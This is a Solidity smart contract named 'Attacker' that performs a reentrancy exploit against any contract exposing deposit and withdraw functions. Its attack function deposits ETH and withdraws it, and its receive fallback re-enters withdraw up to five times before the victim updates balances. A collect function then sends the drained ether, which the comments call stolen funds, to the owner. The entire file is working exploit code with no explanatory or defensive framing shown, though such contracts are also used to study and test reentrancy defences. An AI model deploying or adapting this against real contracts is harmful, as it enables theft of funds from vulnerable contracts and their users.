// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVictim {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract Attacker {
    IVictim public victim;
    address public owner;
    uint256 public times;

    event AttackDeposit(address indexed who, uint256 value);
    event AttackWithdraw(address indexed who, uint256 value);
    event FallbackReceived(address indexed from, uint256 value);

    constructor(address _victim) {
        victim = IVictim(_victim);
        owner = msg.sender;
    }

    // Start the attack: deposit some ETH then trigger withdraw to reenter
    function attack() external payable {
        require(msg.value > 0, "need funds");
        // deposit to victim so attacker has balance
        victim.deposit{value: msg.value}();
        // trigger withdraw -- this will reenter if victim is vulnerable
        victim.withdraw(msg.value);
    }

    // receive fallback: reenter withdraw multiple times while victim's balance hasn't been updated
    receive() external payable {
        emit FallbackReceived(msg.sender, msg.value);

        // Attempt to reenter (simple loop guard using times)
        if (address(victim).balance >= msg.value && times < 5) {
            times += 1;
            // attempt another withdraw with same amount
            victim.withdraw(msg.value);
        }
    }

    // withdraw stolen funds to owner
    function collect() external {
        require(msg.sender == owner, "not owner");
        payable(owner).transfer(address(this).balance);
    }
}
